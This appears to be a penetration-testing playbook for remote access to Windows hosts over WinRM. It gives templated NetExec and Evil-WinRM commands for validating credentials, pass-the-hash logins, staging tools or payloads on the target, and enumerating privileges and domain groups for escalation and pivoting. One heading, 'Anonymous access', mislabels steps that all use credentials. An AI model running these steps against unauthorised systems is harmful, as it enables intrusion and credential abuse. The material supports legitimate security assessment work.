> **Purpose:** WinRM is the cleanest shell on a Windows host when 5985 or 5986 is open and the account is allowed to use it. Validate the credential with NetExec first, then open an Evil-WinRM session for file transfer and PowerShell. If WinRM refuses the account, the credential may still be valid over SMB — do not throw it away.

## Detect WinRM

### Step 01 — Confirm the WinRM listener

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -Pn -sV -p5985,5986 <TARGET_IP>
nmap -p5985,5986 --script http-title <TARGET_IP>
curl -sS -m 5 http://<TARGET_IP>:5985/wsman
```

**Look for:** `5985/tcp open` (HTTP) or `5986/tcp open` (HTTPS), and a `405` or `401` from the WSMan endpoint.
**Decision:** 5985 open → Step 02. Only 5986 → add `-S` to Evil-WinRM in Step 03.
**Next:** Step 02.
**Common mistake:** treating a `405 Method Not Allowed` as a closed service. WSMan only answers POST; the port is still open.
**Evidence:** the port state and the HTTP response code.

### Step 02 — Validate the credential over WinRM

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nxc winrm <TARGET_IP> -u <USERNAME> -p '<PASSWORD>'
nxc winrm <TARGET_IP> -u <USERNAME> -H <NTHASH>
nxc winrm <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -d <DOMAIN>
nxc winrm <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -x whoami
```

**Look for:** `[+]` authentication success and the `whoami` output.
**Decision:** success → Step 03. `STATUS_LOGON_FAILURE` → wrong password or domain; try `--local-auth`. `Access denied` with a valid password → the account lacks WinRM rights.
**Next:** Step 03.
**Common mistake:** assuming any valid domain account can use WinRM. It needs `Remote Management Users` or `Administrators`.
**Evidence:** the authentication line and the remote `whoami`.

## Anonymous access

### Step 03 — Open an Evil-WinRM session

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>'
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -S
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -P <TARGET_PORT>
evil-winrm -i <TARGET_IP> -u <DOMAIN>\\<USERNAME> -p '<PASSWORD>' -r <DOMAIN>
```

**Look for:** the `*Evil-WinRM*` prompt and a successful `whoami`.
**Decision:** shell opens → Step 04 or Step 06. `Connection refused` → 5985 closed; use SMB or WMI. `Access denied` → Step 02 says the account is valid but not authorised.
**Next:** Step 04.
**Common mistake:** using an account that is valid over SMB but not a member of `Remote Management Users`.
**Evidence:** the prompt, `whoami`, and `hostname`.

### Step 04 — Pass the hash

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
evil-winrm -i <TARGET_IP> -u <USERNAME> -H <NTHASH>
evil-winrm -i <TARGET_IP> -u <USERNAME> -H <NTHASH> -S
nxc winrm <TARGET_IP> -u <USERNAME> -H <NTHASH> -x whoami
```

**Look for:** a shell opened with the NT hash and no plaintext password.
**Decision:** hash works → capture proof and enumerate. Failure → the hash may be for a local account; try the `.\` or `--local-auth` form.
**Next:** Step 06.
**Common mistake:** passing a full `LM:NT` pair. Evil-WinRM expects the NT half only.
**Evidence:** the account and the fact that only a hash was used.

## Enumerate

### Step 05 — Upload, download, and stage tools

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
upload <FILE> C:\Windows\Temp\<FILE>
upload <FILE> C:\Users\<USERNAME>\<FILE>
download C:\Users\<USERNAME>\Desktop\proof.txt <OUTPUT_FILE>
download C:\Windows\System32\drivers\etc\hosts <OUTPUT_FILE>
```

**Look for:** a completed transfer and the file appearing at the remote path.
**Decision:** upload works → stage the enumeration script or a payload. Download works → pull proof and configs for offline analysis.
**Next:** Step 06.
**Common mistake:** uploading to a path the account cannot write. `C:\Windows\Temp` is usually writable; the user's profile is safer.
**Evidence:** the local and remote paths, plus a hash or size check.

### Step 06 — Enumerate from the session

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
whoami /priv
whoami /groups
systeminfo
ipconfig /all
net user <USERNAME> /domain
net group "Domain Admins" /domain
qwinsta
netstat -ano
tasklist /svc
```

**Look for:** `SeImpersonatePrivilege`, missing patches, a second network adapter, domain group membership, and other logged-on users.
**Decision:** `SeImpersonate` → Potato-family escalation. A second subnet → pivot. Domain Admin membership → target the DC.
**Next:** the Windows PrivEsc or Tunneling page.
**Common mistake:** running a full enumeration script before reading `whoami /priv` and `ipconfig`. The first two commands decide the path.
**Evidence:** the privilege list, patch level, network adapters, and group membership.

### Step 07 — Tune SSL, proxy, and logging

**Priority:** Conditional · **Run on:** Kali · **Status:** Documented

```bash
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -S --pub-key <FILE> --priv-key <FILE>
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -N
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -U http://<PIVOT_IP>:8080
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -V
evil-winrm -i <TARGET_IP> -u <USERNAME> -p '<PASSWORD>' -l <OUTPUT_FILE>
```

**Look for:** a stable session over HTTPS or through a proxy, and a transcript file.
**Decision:** SSL handshake fails → `-N` skips peer verification. Direct route blocked → use the proxy or a tunnel.
**Next:** Step 06 through the working channel.
**Common mistake:** disabling certificate verification on a production host without recording it. Note the exception in your evidence.
**Evidence:** the connection flags and the transcript path.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 5985 open | Validate with `nxc winrm` (Step 02) | Try every credential interactively |
| Valid but access denied | Check group membership (Step 06) | Assume the password is wrong |
| 5986 only | Evil-WinRM with `-S` (Step 03) | Send plaintext HTTP |
| NT hash only | Pass-the-hash (Step 04) | Ask for the plaintext |
| Proxy required | `-U http://proxy` (Step 07) | Give up on WinRM |
| WinRM refused | SMB or WMI fallback | Stop with a valid credential |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `Connection refused` | 5985 closed or WinRM disabled | Use SMB/WMI, or enable the service |
| `401 Unauthorized` | Bad credential or domain | Try `--local-auth`, check the realm |
| `Access denied` | Account lacks WinRM rights | Add to Remote Management Users or use another account |
| SSL error | Self-signed certificate | `-N`, or provide the key pair |
| Shell dies on a command | Output or AMSI issue | Use `-o`, or run the command through `powershell -c` |

## Evidence

- The WinRM port and TLS posture.
- The credential or hash that authenticated.
- `whoami`, `hostname`, and the privilege list.
- Files uploaded or downloaded, with paths.
- The transcript file for the session.

## References

- `evil-winrm -h`, `nxc winrm -h`.
- Evil-WinRM: <https://github.com/Hackplayers/evil-winrm>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `evil-winrm` and `nxc` help output. No WinRM endpoint was contacted, so every step is **Documented**. Whether an account may use WinRM is environment dependent and decided by group membership, not by the credential alone.
